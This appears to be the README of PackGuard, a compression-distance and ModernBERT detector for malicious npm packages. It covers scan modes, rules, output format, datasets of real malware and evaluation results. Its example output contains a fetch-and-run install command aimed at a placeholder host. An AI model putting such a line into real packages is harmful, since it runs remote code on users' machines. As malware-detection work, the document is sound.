Both come with PackGuard: a scan reads `light-malware.model` and `light-harmless.model` next to the program unless others are named with `--model`. Each file is made without looking at the other, so either can be made anew or grown alone. A package is flagged when one of these checks is above its limit or a rule matches: its code, its telling words, its install commands, the code those start, and its behaviour map.

- **Behaviour maps** connect the dots. A map holds 64 kinds of things a package can do, which of them run as soon as it is loaded, and whose result goes into what: "reads all environment variables, and that goes into what it sends". It also holds 29 facts about the package, such as "no readme". A package is flagged when it is much more like the nearest malware maps than like the nearest harmless ones.
- **Rules** are written like those of YARA and can ask for texts, patterns, actions and flows. A strong rule flags alone, weak ones add points. You can add your own, in the app or in a text file: [`docs/writing-rules.md`](docs/writing-rules.md). The 47 that ship are all strong and are in [`rules/light.txt`](rules/light.txt).
- **You choose how strict it is.** `--false-alarms` takes 0.1, 0.5, 1, 2 (usual), 3, 5 or 10: the percent of harmless packages that the limits should let through as false alarms. Fewer false alarms always mean less malware caught. The rules have no limit to set and flag 0.4% of the check set by themselves, so with the files that ship 0.1 means 0.4.
- **What to expect.** On a locked test that was opened once at the end v21, with 175 rules, caught 80.5% of 668 malware packages and flagged 2.9% of 3,000 random npm packages. The goal was 95% at 2%, so light mode is an option and known mode stays the default. The 47 rules of v22 catch one or two points less on the sets that are still in use; a new locked test needs newer malware. A package that light mode does not flag is not proven harmless.

```bash
build/packguard scan --mode light <package_path>...
```

To make your own files:

```bash
build/packguard light --side malware  -o malware.model  <malware_dir>       # count each side alone
build/packguard light --side harmless -o harmless.model <harmless_dir>
build/packguard light --limits --model malware.model --model harmless.model -B <other_harmless> <other_malware>
build/packguard scan --mode light --model malware.model --model harmless.model <package_path>...
build/packguard light --merge -o all.model part1.model part2.model          # add up files of the same side
```

`--limits` needs packages that neither file has counted, otherwise the limits come out wrong. How it was built and measured: [`experiments/v21/`](experiments/v21/README.md), and the choice of the 47 rules: [`experiments/v22/`](experiments/v22/README.md).

### 5. Train the AI filter

```bash
pip install -r training/requirements.txt
python training/finetune_packguard.py
```

## Scanner output format

The scanner writes one JSON file per package, which stage 2 reads:

```json
{
  "package": "example-pkg",
  "version": "1.0.2",
  "score": 0.41,
  "ignored_small_chunks": 1,
  "threshold": 0.19,
  "flagged": false,
  "seconds": 2.31,
  "matched_packages": [
    { "package": "evil@1.0.0", "group": "1a2b3c4d5e6f", "ncd": 0.41, "chunks": 1 }
  ],
  "chunks": [
    { "file": "install.js", "kind": "js", "start": 0, "ncd": 0.41,
      "threshold": 0.19, "flagged": false,
      "match": { "file": "1a2b3c4d5e6f/evil@1.0.0/index.js", "package": "evil@1.0.0", "start": 0 },
      "near": [ { "group": "1a2b3c4d5e6f", "ncd": 0.41 } ],
      "text": "..." },
    { "file": "stub.js", "kind": "js", "start": 0, "ncd": 0.30,
      "threshold": 0.19, "flagged": false, "ignored": true,
      "match": { "file": "1a2b3c4d5e6f/evil@1.0.0/stub.js", "package": "evil@1.0.0", "start": 0 },
      "text": "..." },
    { "file": "package.json", "kind": "install_script", "start": 0, "ncd": 0.52,
      "threshold": 0.45, "flagged": false,
      "match": { "file": "1a2b3c4d5e6f/evil@1.0.0/install_scripts.txt", "package": "evil@1.0.0", "start": 0 },
      "text": "curl -s http://example.invalid/x | sh" }
  ]
}
```

Lower `ncd` = more similar to known malware. `match` is the closest reference chunk and the reference package it belongs to (the second folder below `reference_dir`, `<package>@<version>` in v1). `matched_packages` lists every reference package that was the closest match of at least one non-ignored chunk, with its code-shape group, its lowest NCD and how many chunks matched it, closest first. `threshold` and `flagged` appear only with `-t`, and `near` only with `-k`. With `-n`, the report also writes `score_raw`, `score_normalized`, `score_view` (`raw` or `normalized`) and `normalized_match` (the closest normalised reference chunk), and `score` is the lower of the two views. With `--mode new`, the report adds `primitive_score`, `primitive_flagged` and `primitive_hits`; `flagged` is then the OR of the NCD rule and the primitive rule. `--mode known` writes the same three fields for the install commands, but next to `script_model` they have no vote. `score` is the lowest NCD among the chunks that were not ignored, and `null` when a package has no JavaScript and no install scripts. `flagged` is not `score <= threshold`: it is true when **any** non-ignored chunk is at or below its own threshold, so an install-script chunk is judged against `-s` (default 0.45) and every other chunk against `-t`. A JavaScript chunk shorter than `-m` is still in `chunks` with `"ignored": true`, but does not set `score`, does not appear in `matched_packages` and does not set the package `flagged`; when every chunk is ignored, the largest one sets the score and `"low_confidence": true` appears at the top. `kind` is `js`, `install_script` or `other`. For `package.json`, `text` is its install-script commands, not the whole file. `text` is the chunk as UTF-8, with bytes that are not valid UTF-8 written as U+FFFD.

## Default configuration (v1 and v4)

| Setting | Value |
|---|---|
| Comparison unit | Per file; files > 16 KB split into 8 KB chunks with 4 KB overlap; the root `package.json` as its install-script commands |
| Compressor | Raw LZMA2 (liblzma), preset 6 (extreme off), 64 KiB dictionary (holds a whole reference chunk plus a whole target chunk), `lc = 3` |
| C(xy) | Estimated as C(x) + C(y\|x), with the reference x as an LZMA preset dictionary |
| Prefilter | LZJD (bottom-1024 min-hash of the LZ phrase set); NCD on the 256 most similar reference chunks |
| Reference set | Every distinct reference chunk except compiled module stubs, which are dropped with `-b 1` |
| Package score | Most suspicious file/chunk (minimum NCD), leaving out JavaScript chunks under 256 bytes and marking them `ignored` |
| Install-script threshold | 0.45 with `-t`, against 0.19 for JavaScript and other files |
| v4 views | Raw plus normalised JavaScript (comments/whitespace removed, identifiers `I`, strings `S`, numbers `N`, base64/hex decoded); package score is the lower view |
| v4 chunking | Fixed 8 KB windows for the raw view, content-defined 2/8/16 KiB boundaries for the normalised view (`-c 2`) |
| v6 known mode | v4 views and chunking plus payload files (`-e 2`), repeat collapsing (`-x 1`) and the benign veto (`-B`); thresholds 0.70 raw, 0.65 normalised, 0.50 install scripts; margins 0.10 raw, 0.07 normalised |
| Stage 1 threshold | Tuned for ~99% malware recall on validation data |
| Stage 2 model | ModernBERT-base, fine-tuned, 8-bit quantized ONNX |

On the v4 mangling benchmark, `-c 2 -n 1 -e 1` raises overall known-family recall from **9.8% to 64.8% at 0.19**, and from 28.7% to **75.2% at 0.30**, while raising benign false alarms from 0% to 2.6% at 0.19. The per-tier table and the CDC ablation are in [`experiments/v4/`](experiments/v4/README.md).

## Datasets

The v1 malware set is in `data/v1/malware_js_0.zip` to `malware_js_f.zip` (encrypted, password `infected`): 5,904 npm packages from the DataDog dataset, stripped to plain `.js` files with no `package.json`. The v2 set is in `data/v2/malware_js_0.zip` to `malware_js_f.zip`: 6,500 packages, one per code shape and newest first, with their install scripts stored as `install_scripts.txt`. See [`dataset_index.md`](dataset_index.md) for how both were built. Sources used:

- [DataDog malicious software packages dataset](https://github.com/DataDog/malicious-software-packages-dataset)
- Backstabber's Knife Collection (Ohm et al., 2020)
- MalwareBench (access on request)
- [OpenSSF malicious-packages](https://github.com/ossf/malicious-packages) (used to confirm live-scan detections)

Benign packages are downloaded from the public npm registry. Near-duplicates are removed and data is **split by publication date** to simulate detecting unseen attacks. v6 adds a raw corpus of 6,014 benign npm tarballs (popular and long-tail, every test package name excluded), filtered into the benign reference set and a validation set; see [`dataset_index.md`](dataset_index.md).

[`test-sets/`](test-sets/README.md) holds the generators, manifests and server scan harness for the large per-mode test sets: 20,135 packages covering the categories of `--mode known` and `--mode new`, each mixed from downloaded DataDog samples and authored inert packages. The plaintext samples stay on the GCE instance.

## Evaluation

- **Metrics:** precision, recall, F1, false alarm rate, processing time, memory use
- **Baseline:** GuardDog, evaluated on the same test data
- **Experiments:** compressor (xz vs. zstd vs. PPMd), chunk size (4 / 8 / 16 KB), with vs. without the AI filter
- **v4:** known malware renamed and mangled through T1–T4 transformations, scored against the v1 reference set; see [`experiments/v4/`](experiments/v4/README.md)
- **v6:** the known mode tuned on a separate validation set (same transforms, different packages) and measured on the v4 benchmark: T1 97.5%, T2 94.2%, T3 94.2%, T4 96.7%, 2.2% benign flagged (default `-q 64`); see [`experiments/v6/`](experiments/v6/README.md)
- **Live test:** 30-day scan of newly published npm packages, confirmed via npm security takedowns and OpenSSF reports

The first stage 1 measurements, on 195 small packages, are in [`experiments/v1/`](experiments/v1/README.md): known malware and renamed clones are flagged with no benign false alarm, but malware from an unseen family mostly is not, which is the job of stage 2. The v4 benchmark adds the missing renamed/mangled measurement: `-c 2 -n 1 -e 1` raises overall known-family recall from 9.8% to 64.8% at 0.19 and from 28.7% to 75.2% at 0.30, with benign false alarms at 2.6% and 3.4%.

## ⚠️ Safety

This project handles **real, active malware**.

- Never run `npm install` on any sample.
- `data/` holds live malware in encrypted zips (password `infected`): extract them only inside WSL or a virtual machine, and never commit the extracted files.
- Keep other samples in their encrypted archives until needed; extract only inside a virtual machine.
- Malware is read strictly as text; PackGuard never executes package code.
- Suspicious live-scan findings are reported responsibly to npm's security team.

## Team

| Member | Role |
|---|---|
| Mayar | AI filter (Python): fine-tuning, evaluation, graphs |
| Fahad | Compression scanner (C): NCD engine, liblzma integration, live scan |

## License

_To be decided._ Third-party components: liblzma (public domain / 0BSD), ModernBERT (Apache 2.0), ONNX Runtime (MIT).
